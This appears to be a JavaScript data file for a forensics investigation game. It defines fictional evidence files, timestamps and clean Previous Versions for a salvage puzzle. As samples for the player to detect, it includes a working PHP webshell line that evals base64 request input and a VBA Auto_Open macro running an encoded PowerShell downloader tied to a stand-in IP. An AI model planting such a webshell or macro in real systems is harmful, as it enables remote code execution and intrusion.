/**
 * The evidence image the Forensic Viewer reads: files recovered from the SeraOS system disk and the surviving
 * Volume Shadow Copy, for the Stage 2 salvage (docs/game-plot.md Phase 2.4 and Phase 3). All times are +0700.
 *
 * This is hand-authored, not random: every file exists to serve a specific beat, and the tests assert those
 * beats. When the shared story file exists (design.md "One story file"), the breach cutoff and the attacker
 * timeline here must match `access.log`, the event logs and the database rows.
 *
 * What the player should find:
 * - A macro-document beat with no timestomping: `Q4_Financial_Report.doc` was modified at 03:58, visibly after
 *   the 02:10 cutoff. Comparing it with its clean pre-breach Previous Version exposes an injected Auto_Open macro,
 *   which triggers Quarantine + restoring the clean version.
 * - Overwritten work photos: `team_photo.jpg` was overwritten at 02:46 (its Application tab is a jumpscare); the clean
 *   pre-02:10 version lives under Previous Versions and is staged for Restore.
 * - A disguised executable: `header_bg.png` in uploads is really a Windows binary (`4D 5A` `MZ`), caught in the Hex
 *   tab despite an old (timestomped) date.
 * - A disguised webshell: `avatar.jpg.php`, caught by its double extension and PHP body.
 * - Deleted documents the attacker removed (Deleted Files node), some worth restoring, one kept as evidence.
 * - A file outside the 13 to 21 Nov window, to prove the date filter excludes it.
 * - Site photos: IMG_0733.JPG and IMG_0784.JPG were overwritten after the cutoff (jumpscare, restore from Previous
 *   Versions). IMG_0735.JPG is an MZ binary under a .JPG name. IMG_0786.JPG is deleted.
 * - Eleven invoice folders (77 photos). Nine fall before 13 Nov and the date preset hides them. IMG_0769.JPG is deleted.
 * - Office documents in My Documents subfolders: Invoice Batch Approval.doc carries a macro appended after the cutoff
 *   (clean Previous Version from 20 Nov 17:25), Structural Safety Audit.doc is a timestomped MZ binary, and four
 *   attacker-deleted documents and photos sit under Deleted Files.
 */
import { BACKUP_DRIVE, BINARIES, BREACH_CUTOFF, BREACH_CUTOFF_LABEL, EXAMINER, RECOVERED_DIR, SALVAGE_WINDOW } from '../../story/index.js';
import { at } from '../core/time.js';

/** The shared story file owns these values (Core Req 14.6); this view keeps the names the viewer already uses. */
export const STORY = Object.freeze({
  /** Breach cutoff: the safe boundary for Shadow Copies (game-plot.md Phase 2.1 outcome). */
  cutoff: BREACH_CUTOFF,
  cutoffLabel: BREACH_CUTOFF_LABEL,
  salvageStart: SALVAGE_WINDOW.start,
  salvageEnd: SALVAGE_WINDOW.end,
  examiner: EXAMINER,
  backupDrive: BACKUP_DRIVE,
  recoveredDir: RECOVERED_DIR
});

/** Tree nodes shown in the left pane. `deleted` is virtual: it collects every file with status 'deleted'. */
export const NODES = [
  { id: 'docs', label: 'My Documents', path: 'C:/My Documents' },
  { id: 'pictures', label: 'My Pictures', path: 'C:/My Documents/My Pictures' },
  { id: 'music', label: 'My Music', path: 'C:/My Documents/My Music' },
  { id: 'uploads', label: 'uploads', path: 'C:/var/www/html/wp-content/uploads/2003/11' },
  { id: 'wintemp', label: 'WINDOWS\\Temp', path: 'C:/WINDOWS/Temp' },
  { id: 'system32', label: 'WINDOWS\\system32', path: 'C:/WINDOWS/system32' }
];

const CLEAN_REPORT = [
  'SERASOFT — Q4 2003 Financial Summary',
  'Prepared by: Finance Dept',
  '',
  'Revenue: 1,284,000',
  'Operating costs: 902,500',
  'Net: 381,500',
  '',
  'Notes: Q4 tracking to plan. Board review scheduled 05 Dec.'
].join('\n');

const MACRO_REPORT = [
  CLEAN_REPORT,
  '',
  "' ---- VBA/Auto_Open ----",
  'Sub Auto_Open()',
  '  Shell("cmd.exe /c powershell -enc aQBlAHgAIAAoAG4AZQB3AC0Abw...")',
  'End Sub',
  "' payload: base64 downloader, calls back to 10.10.162.57"
].join('\n');

/** Author one file. Times are +0700 wall-clock strings. */
const file = (id, props) => ({
  id,
  status: 'active',
  accessedWall: props.modifiedWall,
  ...props,
  created: at(props.createdWall),
  modified: at(props.modifiedWall),
  accessed: at(props.accessedWall ?? props.modifiedWall)
});

const CORE_EVIDENCE = [
  // ---- My Documents ----
  file('doc-q4', {
    name: 'Q4_Financial_Report.doc',
    dir: 'C:/My Documents',
    node: 'docs',
    magic: 'OLE',
    size: 48128,
    createdWall: '2003-11-10 09:15:00',
    modifiedWall: '2003-11-21 03:58:12', // AFTER the 02:10 cutoff — the macro beat, no timestomping
    kind: 'document',
    text: MACRO_REPORT,
    shadow: {
      createdWall: '2003-11-19 17:42:00',
      size: 46080,
      text: CLEAN_REPORT,
      note: 'Clean quarterly report, pre-breach. No macros.'
    }
  }),
  file('doc-contacts', {
    name: 'Staff_Contacts.xlsx',
    dir: 'C:/My Documents',
    node: 'docs',
    magic: 'ZIP',
    size: 20734,
    createdWall: '2003-09-02 11:00:00',
    modifiedWall: '2003-11-18 16:20:00',
    kind: 'binary',
    text: 'Name,Dept,Ext\nFinance team contact sheet'
  }),
  file('doc-notes', {
    name: 'Meeting_Notes_Nov.txt',
    dir: 'C:/My Documents',
    node: 'docs',
    magic: 'TEXT',
    size: 3180,
    createdWall: '2003-11-05 10:00:00',
    modifiedWall: '2003-11-19 14:05:00',
    kind: 'text',
    text: 'Nov standup notes\n- finalise Q4 report\n- renew SSL cert\n- order new backup drive for E:'
  }),
  file('doc-old', {
    name: 'archive_2002_summary.txt',
    dir: 'C:/My Documents',
    node: 'docs',
    magic: 'TEXT',
    size: 1944,
    createdWall: '2002-12-30 09:00:00',
    modifiedWall: '2003-11-03 08:30:00', // BEFORE the salvage window: excluded by the date preset
    kind: 'text',
    text: '2002 year-end summary (archived).'
  }),

  // ---- My Pictures ----
  file('pic-team', {
    name: 'team_photo.jpg',
    dir: 'C:/My Documents/My Pictures',
    node: 'pictures',
    magic: 'JPEG',
    size: 8192,
    createdWall: '2003-11-15 12:30:00',
    modifiedWall: '2003-11-21 02:46:50', // overwritten after the cutoff — preview jumpscare
    kind: 'image',
    preview: { imageKind: 'corrupt', jumpscare: true, caption: 'team_photo.jpg (current)' },
    exif: { camera: 'Canon PowerShot G3', takenWall: '2003-11-15 12:28:41', dimensions: '2048x1536' },
    shadow: {
      createdWall: '2003-11-15 12:31:00',
      size: 523144,
      note: 'Original group photo, 2048x1536.',
      preview: { imageKind: 'photo-team', caption: 'team_photo.jpg (Shadow Copy, 15 Nov)' }
    }
  }),
  file('pic-party', {
    name: 'office_party.jpg',
    dir: 'C:/My Documents/My Pictures',
    node: 'pictures',
    magic: 'JPEG',
    size: 441003,
    createdWall: '2003-11-16 20:10:00',
    modifiedWall: '2003-11-16 20:10:00',
    kind: 'image',
    preview: { imageKind: 'photo-party', caption: 'office_party.jpg' },
    exif: { camera: 'Canon PowerShot G3', takenWall: '2003-11-16 20:09:12', dimensions: '1600x1200' }
  }),
  file('pic-product', {
    name: 'product_shot.png',
    dir: 'C:/My Documents/My Pictures',
    node: 'pictures',
    magic: 'PNG',
    size: 288114,
    createdWall: '2003-11-17 09:45:00',
    modifiedWall: '2003-11-17 09:45:00',
    kind: 'image',
    preview: { imageKind: 'product', caption: 'product_shot.png' }
  }),

  // ---- My Music (audio evidence) ----
  file('aud-voicemail', {
    name: 'voicemail_nov18.wav',
    dir: 'C:/My Documents/My Music',
    node: 'music',
    magic: 'WAV',
    size: 176444,
    createdWall: '2003-11-18 08:05:00',
    modifiedWall: '2003-11-18 08:05:00',
    kind: 'audio',
    preview: { caption: 'voicemail_nov18.wav', durationSec: 11, tone: 440 }
  }),
  file('aud-interview', {
    name: 'interview_recording.wav',
    dir: 'C:/My Documents/My Music',
    node: 'music',
    magic: 'WAV',
    size: 982100,
    createdWall: '2003-11-14 15:20:00',
    modifiedWall: '2003-11-14 15:20:00',
    kind: 'audio',
    preview: { caption: 'interview_recording.wav', durationSec: 42, tone: 330 }
  }),

  // ---- uploads/ (web directory) ----
  file('up-header', {
    name: 'header_bg.png',
    dir: 'C:/var/www/html/wp-content/uploads/2003/11',
    node: 'uploads',
    magic: 'MZ', // really a Windows executable, despite the .png name and old date
    size: 24064,
    createdWall: '2003-11-11 02:33:00',
    modifiedWall: '2003-11-11 02:33:00', // timestomped to look old; the MZ header gives it away
    kind: 'binary',
    text: 'This program cannot be run in DOS mode.',
    note: 'Served from uploads/, but the bytes are a PE executable.'
  }),
  file('up-avatar', {
    name: 'avatar.jpg.php',
    dir: 'C:/var/www/html/wp-content/uploads/2003/11',
    node: 'uploads',
    magic: 'TEXT',
    size: 742,
    createdWall: '2003-11-21 02:29:40',
    modifiedWall: '2003-11-21 02:29:40', // after the cutoff
    kind: 'text',
    text: "<?php // avatar\nif (isset($_REQUEST['c'])) { eval(base64_decode($_REQUEST['c'])); }\n?>",
    note: 'Double extension .jpg.php: a webshell disguised as an image upload.'
  }),

  // ---- Deleted Files (attacker removed these) ----
  file('del-clientdb', {
    name: 'Client_Database_Backup.mdb',
    dir: 'C:/My Documents',
    node: 'docs',
    status: 'deleted',
    magic: 'OLE',
    size: 2097152,
    createdWall: '2003-11-12 22:00:00',
    modifiedWall: '2003-11-20 23:50:00',
    kind: 'binary',
    text: 'Client records database backup.'
  }),
  file('del-ssn', {
    name: 'employee_SSNs.xlsx',
    dir: 'C:/My Documents',
    node: 'docs',
    status: 'deleted',
    magic: 'ZIP',
    size: 30211,
    createdWall: '2003-10-28 10:00:00',
    modifiedWall: '2003-11-21 02:33:05', // deleted during the intrusion — evidence of exfiltration
    kind: 'binary',
    text: 'Employee SSN spreadsheet (sensitive).'
  }),
  file('del-budget', {
    name: 'budget_2004_draft.docx',
    dir: 'C:/My Documents',
    node: 'docs',
    status: 'deleted',
    magic: 'ZIP',
    size: 41882,
    createdWall: '2003-11-09 13:15:00',
    modifiedWall: '2003-11-19 11:40:00',
    kind: 'binary',
    text: '2004 budget draft.'
  })
];

const pad = n => String(n).padStart(2, '0');
const DOCS_DIR = 'C:/My Documents';
const SITE_DIR = `${DOCS_DIR}/My Pictures/2003-11-16 Site Inspection`;
const HANDOVER_DIR = `${DOCS_DIR}/My Pictures/2003-11-20 Exterior Handover`;

/** A Canon photo in My Pictures. `digits` is the IMG number, which also makes the file ID. */
const canonPhoto = (digits, dir, { created, modified, size, ...extra }) => file(`pic-${digits}`, {
  name: `IMG_${digits}.JPG`,
  dir,
  node: 'pictures',
  magic: 'JPEG',
  kind: 'image',
  size,
  createdWall: created,
  modifiedWall: modified,
  preview: { imageKind: 'site-photo', caption: `IMG_${digits}.JPG` },
  ...extra
});

/** Site photos from the two field folders. IMG_0733 and IMG_0784 are the overwritten (jumpscare) photos. */
const SITE_PHOTOS = [
  canonPhoto('0731', SITE_DIR, { created: '2003-11-16 10:12:00', modified: '2003-11-16 10:12:00', size: 2214880 }),
  canonPhoto('0732', SITE_DIR, { created: '2003-11-16 10:14:00', modified: '2003-11-16 10:14:00', size: 2187104 }),
  canonPhoto('0733', SITE_DIR, {
    created: '2003-11-16 10:16:00',
    modified: '2003-11-21 02:44:00', // after the 02:10 cutoff: overwritten
    size: 8192,
    preview: { imageKind: 'corrupt', jumpscare: true, caption: 'IMG_0733.JPG (current)' },
    shadow: {
      createdWall: '2003-11-16 10:16:00',
      size: 2236912,
      note: 'Original capture from the site visit, intact.',
      preview: { imageKind: 'site-photo', caption: 'IMG_0733.JPG (Shadow Copy, 16 Nov)' }
    }
  }),
  canonPhoto('0734', SITE_DIR, { created: '2003-11-16 10:21:00', modified: '2003-11-16 10:21:00', size: 2198560 }),
  file('pic-0735', {
    name: 'IMG_0735.JPG',
    dir: SITE_DIR,
    node: 'pictures',
    magic: 'MZ', // a Windows executable under a .JPG name
    size: 24576,
    createdWall: '2003-11-16 10:30:00',
    modifiedWall: '2003-11-16 10:30:00',
    kind: 'binary',
    text: 'This program cannot be run in DOS mode.',
    note: 'Named as a photo, but the bytes are an MZ executable.'
  }),
  canonPhoto('0782', HANDOVER_DIR, { created: '2003-11-20 14:02:00', modified: '2003-11-20 14:02:00', size: 2301456 }),
  canonPhoto('0783', HANDOVER_DIR, { created: '2003-11-20 14:04:00', modified: '2003-11-20 14:04:00', size: 2264390 }),
  canonPhoto('0784', HANDOVER_DIR, {
    created: '2003-11-20 14:06:00',
    modified: '2003-11-21 02:47:00', // after the 02:10 cutoff: overwritten
    size: 8192,
    preview: { imageKind: 'corrupt', jumpscare: true, caption: 'IMG_0784.JPG (current)' },
    shadow: {
      createdWall: '2003-11-20 14:06:00',
      size: 2279016,
      note: 'Original capture from the handover, intact.',
      preview: { imageKind: 'site-photo', caption: 'IMG_0784.JPG (Shadow Copy, 20 Nov)' }
    }
  }),
  canonPhoto('0785', HANDOVER_DIR, { created: '2003-11-20 14:12:00', modified: '2003-11-20 14:12:00', size: 2245718 }),
  canonPhoto('0786', HANDOVER_DIR, {
    created: '2003-11-20 14:20:00',
    modified: '2003-11-20 16:40:00',
    size: 2198016,
    status: 'deleted'
  })
];

/** The four base invoice images. Each photo draws one of them; byte sizes vary a little per photo. */
const INVOICE_BASE_BYTES = { 1: 1184256, 2: 1097728, 3: 1261568, 4: 968704 };
/** The asset order repeats every seven photos. Each folder starts at a different point in the cycle. */
const INVOICE_CYCLE = [1, 3, 2, 4, 1, 2, 4];
/** Invoice folders in My Pictures: name, and the first and last IMG number in the folder. */
const INVOICE_FOLDERS = [
  ['2003-09-18 Concrete Supply Invoices', 502, 508],
  ['2003-09-29 Electrical Material Invoices', 514, 519],
  ['2003-10-06 Plumbing & Fixtures Invoices', 531, 538],
  ['2003-10-14 Lumber & Framing Invoices', 550, 556],
  ['2003-10-22 Equipment Rental Invoices', 572, 577],
  ['2003-10-30 Roofing & Insulation Invoices', 594, 601],
  ['2003-11-04 Steel & Rebar Invoices', 620, 628],
  ['2003-11-09 Subcontractor Billing Invoices', 645, 651],
  ['2003-11-11 Masonry & Cement Invoices', 668, 673],
  ['2003-11-15 Paint & Finishing Invoices', 712, 718],
  ['2003-11-19 Hardware & Fasteners Invoices', 764, 769]
];
/** 77 invoice photos. Folders dated before 13 Nov are the old noise the date preset hides. */
const INVOICE_PHOTOS = INVOICE_FOLDERS.flatMap(([folder, first, last], folderIndex) => {
  const date = folder.slice(0, 10);
  const dir = `${DOCS_DIR}/My Pictures/${folder}`;
  return Array.from({ length: last - first + 1 }, (_, i) => {
    const n = first + i;
    const digits = String(n).padStart(4, '0');
    const asset = INVOICE_CYCLE[(i + folderIndex) % INVOICE_CYCLE.length];
    const minutes = 8 * 60 + ((n * 37) % 540); // between 08:00 and 16:59, varied per photo
    const stamp = `${date} ${pad(Math.floor(minutes / 60))}:${pad(minutes % 60)}:00`;
    return canonPhoto(digits, dir, {
      created: stamp,
      modified: stamp,
      size: INVOICE_BASE_BYTES[asset] + ((n * 7919) % 9001),
      preview: { imageKind: 'invoice', asset: `inv_base_0${asset}.jpg`, caption: `IMG_${digits}.JPG` },
      ...(n === 769 ? { status: 'deleted' } : {})
    });
  });
});

const LEGAL_DIR = `${DOCS_DIR}/Legal`;
const ACCOUNTING_DIR = `${DOCS_DIR}/Accounting`;
const FIELD_DIR = `${DOCS_DIR}/Field Reports`;
const OPERATIONS_DIR = `${DOCS_DIR}/Operations`;

const CLEAN_BATCH = ['Invoice batch approval, Nov 2003', 'Batch 21: 14 invoices approved', 'Approved by: site finance'].join('\n');
const MACRO_BATCH = [
  CLEAN_BATCH,
  '',
  "' ---- VBA/Auto_Open ----",
  'Sub Auto_Open()',
  "  ' downloader omitted from the evidence text",
  'End Sub'
].join('\n');

/** Office documents in the My Documents subfolders. */
const OFFICE_DOCS = [
  file('doc-lease', {
    name: 'Warehouse Lease Agreement.pdf', dir: LEGAL_DIR, node: 'docs', magic: 'PDF', size: 286720,
    createdWall: '2003-10-28 09:00:00', modifiedWall: '2003-11-04 13:10:00', kind: 'document',
    text: 'Warehouse lease agreement, signed copy.'
  }),
  file('doc-subcontract', {
    name: 'Subcontractor Agreement - Revised.doc', dir: LEGAL_DIR, node: 'docs', magic: 'OLE', size: 61440,
    createdWall: '2003-11-10 09:30:00', modifiedWall: '2003-11-14 10:22:00', kind: 'document',
    text: 'Subcontractor agreement, revised draft.'
  }),
  file('doc-permit', {
    name: 'Building Permit Compliance.pdf', dir: LEGAL_DIR, node: 'docs', magic: 'PDF', size: 348160,
    createdWall: '2003-11-17 15:00:00', modifiedWall: '2003-11-19 09:34:00', kind: 'document',
    text: 'Building permit compliance checklist.'
  }),
  file('doc-tender', {
    name: 'Tender Bid Proposal - Final.doc', dir: LEGAL_DIR, node: 'docs', status: 'deleted', magic: 'OLE', size: 73728,
    createdWall: '2003-11-18 11:00:00', modifiedWall: '2003-11-20 18:05:00', kind: 'document',
    text: 'Tender bid proposal, final version.'
  }),
  file('doc-expenses', {
    name: 'October Material Expenses.xls', dir: ACCOUNTING_DIR, node: 'docs', magic: 'OLE', size: 37888,
    createdWall: '2003-10-31 16:00:00', modifiedWall: '2003-11-07 16:02:00', kind: 'binary',
    text: 'October material expenses, by supplier.'
  }),
  file('doc-procurement', {
    name: 'Q4 Procurement Budget.xls', dir: ACCOUNTING_DIR, node: 'docs', magic: 'OLE', size: 45056,
    createdWall: '2003-11-12 10:00:00', modifiedWall: '2003-11-15 16:45:00', kind: 'binary',
    text: 'Q4 procurement budget, by category.'
  }),
  file('doc-pricelist', {
    name: 'Vendor Price List Nov 2003.xls', dir: ACCOUNTING_DIR, node: 'docs', magic: 'OLE', size: 29696,
    createdWall: '2003-11-17 09:00:00', modifiedWall: '2003-11-18 11:05:00', kind: 'binary',
    text: 'Vendor price list, November 2003.'
  }),
  file('doc-payroll', {
    name: 'Payroll Reconciliation Nov 2003.xls', dir: ACCOUNTING_DIR, node: 'docs', status: 'deleted', magic: 'OLE', size: 51200,
    createdWall: '2003-11-19 08:00:00', modifiedWall: '2003-11-20 16:50:00', kind: 'binary',
    text: 'Payroll reconciliation, November 2003.'
  }),
  file('doc-invoice-batch', {
    name: 'Invoice Batch Approval.doc', dir: ACCOUNTING_DIR, node: 'docs', magic: 'OLE', size: 98304,
    createdWall: '2003-11-14 13:00:00', modifiedWall: '2003-11-21 02:38:00', // after the cutoff: macro appended
    kind: 'document',
    text: MACRO_BATCH,
    note: 'Macro appended after the cutoff. Quarantine it and stage the clean Previous Version.',
    shadow: {
      createdWall: '2003-11-20 17:25:00',
      size: 94208,
      note: 'Clean batch approval sheet, pre-breach. No macros.',
      text: CLEAN_BATCH
    }
  }),
  file('doc-structural', {
    name: 'Structural Safety Audit.doc', dir: FIELD_DIR, node: 'docs', magic: 'MZ', size: 24576,
    createdWall: '2003-10-20 08:00:00', modifiedWall: '2003-11-11 14:05:00', // timestomped, before the 13 Nov window
    kind: 'binary',
    text: 'This program cannot be run in DOS mode.',
    note: 'Timestomped to an older date. An MZ header under a .doc name.'
  }),
  file('doc-site-b', {
    name: 'Site B Inspection Report.doc', dir: FIELD_DIR, node: 'docs', magic: 'OLE', size: 53248,
    createdWall: '2003-11-16 08:30:00', modifiedWall: '2003-11-17 14:18:00', kind: 'document',
    text: 'Site B inspection report.'
  }),
  file('doc-minutes', {
    name: 'Weekly Progress Minutes W46.doc', dir: FIELD_DIR, node: 'docs', magic: 'OLE', size: 40960,
    createdWall: '2003-11-18 09:00:00', modifiedWall: '2003-11-19 17:12:00', kind: 'document',
    text: 'Weekly progress minutes, week 46.'
  }),
  file('doc-handover', {
    name: 'Client Handover Schedule.xls', dir: OPERATIONS_DIR, node: 'docs', magic: 'OLE', size: 33792,
    createdWall: '2003-11-19 09:00:00', modifiedWall: '2003-11-20 15:40:00', kind: 'binary',
    text: 'Client handover schedule.'
  })
];

/**
 * The four files the intruder planted under C:\WINDOWS (apps/story/malware.js): the stager, the payload it
 * downloads, and the two programs the payload drops. Content, sizes and install times come from the story file, so
 * the viewer, the Terminal and the Event Viewer agree. The three MZ files have different content, so different hashes.
 */
const PLANTED = BINARIES.map(b =>
  file(b.id, {
    name: b.name,
    dir: b.path.slice(0, b.path.lastIndexOf('/')),
    node: b.path.includes('/Temp/') ? 'wintemp' : 'system32',
    magic: b.kind === 'mz' ? 'MZ' : 'TEXT',
    size: b.kind === 'mz' ? { 'file-payload-exe': 61440, 'file-wdog-exe': 28672, 'file-apache-helper-exe': 36864 }[b.id] : b.content.length,
    createdWall: b.installed,
    modifiedWall: b.installed,
    kind: b.kind === 'mz' ? 'binary' : 'text',
    text: b.kind === 'mz' ? b.content.slice(b.content.indexOf('This program')) : b.content,
    note: {
      stager: 'Batch stager. Downloads msupd32.exe and starts it. Run by the shell the web server spawned.',
      payload: 'Windows executable. Drops wdog.exe and apache_helper.exe and installs the persistence items.',
      dropped: 'Windows executable dropped by msupd32.exe. Read-only, system and hidden.'
    }[b.role]
  })
);

/** Every file in the evidence image: the core set, the planted files, then the site photos, invoices and office documents. */
export const EVIDENCE = [...CORE_EVIDENCE, ...PLANTED, ...SITE_PHOTOS, ...INVOICE_PHOTOS, ...OFFICE_DOCS];

/** Volume Shadow Copy snapshots as a flat list (the Previous Versions tab needs their own objects). */
export const SHADOW_COPIES = EVIDENCE.filter(f => f.shadow).map(f => ({
  fileId: f.id,
  createdAt: at(f.shadow.createdWall),
  size: f.shadow.size,
  note: f.shadow.note,
  text: f.shadow.text,
  preview: f.shadow.preview
}));
